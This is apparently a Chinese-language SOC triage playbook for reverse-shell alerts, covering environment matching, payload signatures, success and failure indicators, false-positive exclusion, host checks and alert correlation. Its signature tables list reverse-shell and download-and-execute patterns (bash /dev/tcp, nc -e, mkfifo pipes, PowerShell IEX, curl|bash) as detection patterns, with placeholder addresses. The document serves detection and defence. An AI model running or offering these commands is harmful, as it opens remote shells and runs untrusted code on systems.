# 反弹 Shell 告警研判 Skill

## D1 - 环境匹配度

### 需确认项
- **操作系统**：Linux（Bash/Python/Perl）/ Windows（PowerShell/cmd）
- **网络策略**：出站是否受限，能否主动外联
- **已知服务**：是否有合法的远程管理工具（Ansible/SaltStack）

### 匹配判定
| 告警特征 | 目标环境 | 判定 |
|----------|---------|------|
| `bash -i >& /dev/tcp/` | Linux + 可出网 | ✅ 高危匹配 |
| `python -c 'import socket...'` | 已安装 Python + 可出网 | ✅ 匹配 |
| `powershell -nop -c "$client = New-Object..."` | Windows 服务器 | ✅ 匹配 |
| `nc -e /bin/sh` | 已安装 netcat | ✅ 匹配 |
| Linux 反弹命令 → Windows 目标 | 不匹配 | ❌ 无效攻击 |

---

## D2 - 流量载荷分析

### 关键特征

| 特征 | 攻击意图 |
|------|---------|
| `bash -i >& /dev/tcp/<IP>/<PORT> 0>&1` | Bash TCP 反弹 Shell |
| `python -c 'import socket,subprocess,os;...'` | Python 反弹 Shell |
| `perl -e 'use Socket;...'` | Perl 反弹 Shell |
| `php -r '$sock=fsockopen(...)'` | PHP 反弹 Shell |
| `ruby -rsocket -e 'f=TCPSocket.open(...)'` | Ruby 反弹 Shell |
| `nc -e /bin/sh <IP> <PORT>` | Netcat 反弹 Shell |
| `powershell IEX(New-Object Net.WebClient).DownloadString(...)` | PowerShell 下载并执行 |
| `mkfifo /tmp/f; nc <IP> <PORT> < /tmp/f \| /bin/sh > /tmp/f 2>&1` | 命名管道反弹 |
| Base64 编码的反弹命令 | 编码绕过检测 |
| `curl/wget <URL> \| bash` | 下载并执行远程脚本 |

### 网络特征
- 内网主机 **主动外联** 到外部 IP 的非常见端口
- TCP 长连接保持（Shell 会话）
- 交互式流量模式（请求-响应交替）

---

## D3 - 响应特征分析

### 反弹成功特征
| 指标 | 表现 |
|------|------|
| 网络连接 | 建立到外部 IP 的 TCP 连接并保持 |
| 流量模式 | 双向交互式数据传输（命令+结果） |
| 进程树 | Web/应用进程 → sh/bash → 其他命令 |
| 持续时间 | 连接持续数分钟到数小时 |

### 反弹失败特征
| 指标 | 表现 |
|------|------|
| 网络 | 无外联连接建立（防火墙阻断） |
| 进程 | 短暂的 sh 进程后立即退出 |
| 日志 | `Connection refused` / `Connection timed out` |

---

## D4 - 业务误报排除

### 常见误报场景

1. **运维远程管理工具**
   - 特征：Ansible/SaltStack/Puppet 通过 SSH 执行远程命令
   - 区分：连接目标为已知运维服务器，使用标准 SSH 端口，有对应的任务记录

2. **开发调试的远程连接**
   - 特征：开发人员使用 `ssh -R` / `ngrok` 做端口转发调试
   - 区分：连接人为已知开发人员，操作在工作时间，目标为开发/测试环境

3. **监控采集 Agent**
   - 特征：Zabbix/Prometheus Agent 主动上报数据到监控服务器
   - 区分：连接目标为已知监控平台 IP，通信协议和端口固定

---

## D5 - 主机侧联动校验

### 必查项目

| 检查点 | 命令/位置 | 异常表现 |
|--------|----------|---------|
| 可疑进程 | `ps auxf` | 进程树：Apache/nginx/java → bash → 子命令 |
| 网络连接 | `netstat -antp \| grep ESTABLISHED` | 到外部 IP 的异常长连接 |
| 进程文件描述符 | `ls -la /proc/<PID>/fd` | stdin/stdout/stderr 重定向到 socket |
| 命令历史 | `.bash_history` / `auditd` | `wget`、`curl`、`chmod +x` 等可疑操作 |
| 临时文件 | `ls -la /tmp/ /dev/shm/` | 新增的脚本文件或管道文件（`mkfifo`） |
| 定时任务 | `crontab -l` / `/etc/cron.d/` | 新增的反弹 Shell 定时任务（持久化） |

---

## D6 - 时空关联分析

### 横向关联
- 同一外联目标 IP 是否有多台内网主机连接（批量失陷）
- 攻击者 IP 是否有其他攻击记录

### 纵向关联
- 目标主机在反弹 Shell 前后是否出现：
  - Web 漏洞利用告警（RCE / 文件上传 / 命令注入）
  - Webshell 告警（通过 Webshell 执行反弹）
  - 提权操作告警
  - 横向移动告警
  - 数据外传 / 挖矿告警

### 判定权重

| 关联组合 | 定性 |
|---------|------|
| D5 发现异常外联 + 进程树异常 | **真告警 - 已失陷** |
| D2 载荷含反弹命令 + D3 连接失败 | **真告警 - 攻击尝试（出站被阻断）** |
| 伴随前置漏洞利用 + 反弹成功 | **真告警 - 已失陷（攻击链完成）** |
| D4 确认为运维/监控工具 | **误报 - 关闭** |
